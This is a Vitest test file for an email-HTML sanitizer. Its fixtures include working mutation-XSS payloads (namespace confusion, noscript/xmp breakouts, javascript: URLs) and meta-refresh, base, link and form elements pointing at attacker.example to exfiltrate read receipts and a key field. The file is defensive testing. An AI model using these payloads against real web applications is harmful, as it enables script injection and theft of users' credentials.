import { describe, expect, it } from 'vitest';

import { sanitizeEmailHtml } from './api';

/**
 * Gitea #26: `sanitizeEmailHtml` ran ONE parse → walk → serialize pass, and its
 * output is re-parsed by the browser at the `contentEditable` sinks in
 * `Compose.tsx`. A payload that is inert through pass 1 can re-parse into an
 * active `on*` handler (mutation XSS) in the trusted app origin, where the
 * `pk_` API key lives in localStorage.
 *
 * These cases are permanent: every assertion is made on the result AFTER a
 * second parse, which is the parser the sink uses.
 */

/** The two probes from the issue. */
const PROBES: readonly string[] = [
  '<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=window.__xss=1>',
  '<noscript><p title="</noscript><img src=x onerror=window.__xss=1>">',
];

/**
 * Re-parse exactly the way the sink does: `innerHTML` on a live document, which
 * is the scripting-enabled parser (`DOMParser` parses with scripting disabled
 * and is therefore not the parser that would resurrect a payload).
 */
function reparseAtSink(html: string): HTMLElement {
  const host = document.createElement('div');
  host.innerHTML = html;
  return host;
}

function attributeNames(root: HTMLElement): string[] {
  return Array.from(root.querySelectorAll('*')).flatMap((element) =>
    Array.from(element.attributes).map((attribute) => attribute.name.toLowerCase()),
  );
}

function attributeValues(root: HTMLElement): string[] {
  return Array.from(root.querySelectorAll('*')).flatMap((element) =>
    Array.from(element.attributes).map((attribute) => attribute.value),
  );
}

function tagNames(root: HTMLElement, selector: string): string[] {
  return Array.from(root.querySelectorAll(selector)).map((node) => node.tagName.toLowerCase());
}

describe('sanitizeEmailHtml (Gitea #26, mutation XSS)', () => {
  it.each(PROBES)(
    'survives the sink re-parse with no handler and no mXSS vehicle: %#',
    (probe) => {
      const output = sanitizeEmailHtml(probe);
      const reparsed = reparseAtSink(output);

      const handlers = attributeNames(reparsed).filter((name) => name.startsWith('on'));
      expect(handlers, `inline handlers survived: ${output}`).toEqual([]);
      expect(reparsed.querySelectorAll('img[onerror]'), output).toHaveLength(0);
      expect(tagNames(reparsed, 'svg, math, template'), output).toEqual([]);
      expect(tagNames(reparsed, 'noscript, noembed, xmp, plaintext'), output).toEqual([]);
      expect(tagNames(reparsed, 'script, iframe, object, embed'), output).toEqual([]);

      // No URL that executes script in the app origin reaches the sink either.
      const executable = attributeValues(reparsed)
        .map((value) => value.replace(/[\u0000-\u0020]+/g, ''))
        .filter((value) => /^(javascript|vbscript):/i.test(value));
      expect(executable, `executable URL survived: ${output}`).toEqual([]);
    },
  );

  it('drops the scripting-flag RAWTEXT vehicles noscript, noembed, xmp and plaintext entirely', () => {
    // Security-judge review of the #26 fix: DOMParser parses with scripting
    // DISABLED, so these elements' content rides as inert text through the
    // sanitizer — but the sink (innerHTML, scripting ENABLED) parses them as
    // RAWTEXT, where an early closing tag inside an attribute resurrects a
    // payload. jsdom cannot see this (its innerHTML is also scripting-disabled),
    // so the deterministic closure is dropping the vehicles outright.
    const inputs = [
      '<noscript><p title="</noscript><img src=x onerror=window.__xss=1>">',
      '<noembed><p title="</noembed><img src=x onerror=window.__xss=1>">',
      '<xmp><p title="</xmp><img src=x onerror=window.__xss=1>">',
      '<plaintext><img src=x onerror=window.__xss=1>',
    ];
    for (const input of inputs) {
      const output = sanitizeEmailHtml(input);
      const reparsed = reparseAtSink(output);
      expect(
        tagNames(reparsed, 'noscript, noembed, xmp, plaintext'),
        `RAWTEXT vehicle survived: ${input} -> ${output}`,
      ).toEqual([]);
      // The security property is ELEMENT-level: no scripting-flag vehicle
      // reaches the sink, so no parser can switch to RAWTEXT mid-attribute and
      // resurrect the payload. Payload TEXT inside a quoted attribute value is
      // inert in every engine (attribute values never re-parse as markup), so
      // the assertions target the re-parsed tree, not the raw string.
      const handlers = attributeNames(reparsed).filter((name) => name.startsWith('on'));
      expect(handlers, `inline handlers survived: ${input} -> ${output}`).toEqual([]);
      expect(reparsed.querySelectorAll('img[onerror]'), output).toHaveLength(0);
      expect(sanitizeEmailHtml(output), `not a fixed point: ${input}`).toBe(output);
    }
  });

  it('keeps ordinary draft formatting (no over-stripping)', () => {
    const draft =
      '<p>Hello <b>bold</b>, <i>italic</i> and <u>underline</u>.</p>' +
      '<p><a href="https://example.com/page?a=1&amp;b=2">a link</a></p>';
    const reparsed = reparseAtSink(sanitizeEmailHtml(draft));

    expect(reparsed.querySelectorAll('p')).toHaveLength(2);
    expect(reparsed.querySelectorAll('b')).toHaveLength(1);
    expect(reparsed.querySelectorAll('i')).toHaveLength(1);
    expect(reparsed.querySelectorAll('u')).toHaveLength(1);
    expect(reparsed.querySelector('a')?.getAttribute('href')).toBe(
      'https://example.com/page?a=1&b=2',
    );
    expect(reparsed.textContent).toContain('Hello bold, italic and underline.');
  });

  it('drops a payload the parser re-parents instead of handing it to the sink', () => {
    // Table foster-parenting: pass 1 moves `<noframes>` out of the table, so the
    // serialization still carries the `onerror=` text and is not yet a fixed
    // point. Re-checking the serialization (the re-check loop) removes it.
    const input = '<table><noframes><img src=x onerror=alert(1)>';
    const output = sanitizeEmailHtml(input);

    expect(output).toBe('<table></table>');
    expect(output).not.toMatch(/onerror/i);
    expect(sanitizeEmailHtml(output)).toBe(output);
  });

  it('converges when its own output is fed back (idempotence)', () => {
    const cases: readonly string[] = [
      '<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=window.__xss=1>' +
        '<p>text</p><template><img src=y onerror=window.__xss=2></template>' +
        '<a href="javascript:window.__xss=3">click</a>',
      ...PROBES,
      '<p>plain</p><b>draft</b>',
    ];

    for (const input of cases) {
      const output = sanitizeEmailHtml(input);
      expect(sanitizeEmailHtml(output), `not a fixed point: ${input}`).toBe(output);
      expect(sanitizeEmailHtml(sanitizeEmailHtml(output))).toBe(output);
    }
  });
});

describe('navigation machinery in mail bodies (Gitea #119)', () => {
  /**
   * `<meta http-equiv="refresh">` placed after body content stays in `<body>`
   * and IS honoured by browsers, so opening a mail navigated the sandboxed
   * reader frame to the sender's URL immediately — a read receipt with no
   * "Load images" consent, followed by a phishing page inside the reader
   * chrome. `link`, `base` and `form` are the same class of mail-body
   * machinery (remote stylesheet fetch, link rewriting, credential-shaped
   * input), so the sanitizer drops all four before any attribute is read.
   */
  const payloads: readonly string[] = [
    '<p>Hi</p><meta http-equiv="refresh" content="0; url=https://attacker.example/opened?mid=1">',
    '<meta http-equiv="refresh" content="0; url=https://attacker.example/">',
    '<p>x</p><link rel="stylesheet" href="https://attacker.example/x.css">',
    '<base href="https://attacker.example/"><p>y</p>',
    '<form action="https://attacker.example/collect"><input name="pk"></form>',
  ];

  it.each(payloads)('leaves no navigation element at the sink: %#', (payload) => {
    const output = sanitizeEmailHtml(payload);
    const reparsed = reparseAtSink(output);

    expect(reparsed.querySelector('meta, link, base, form'), `element survived: ${output}`).toBeNull();
    expect(output.toLowerCase()).not.toContain('http-equiv');
    expect(output).not.toContain('attacker.example');
  });

  it('keeps the readable content around a dropped element', () => {
    const reparsed = reparseAtSink(
      sanitizeEmailHtml('<meta http-equiv="refresh" content="0; url=https://attacker.example/"><p>kept</p>'),
    );
    expect(reparsed.textContent).toContain('kept');
  });
});
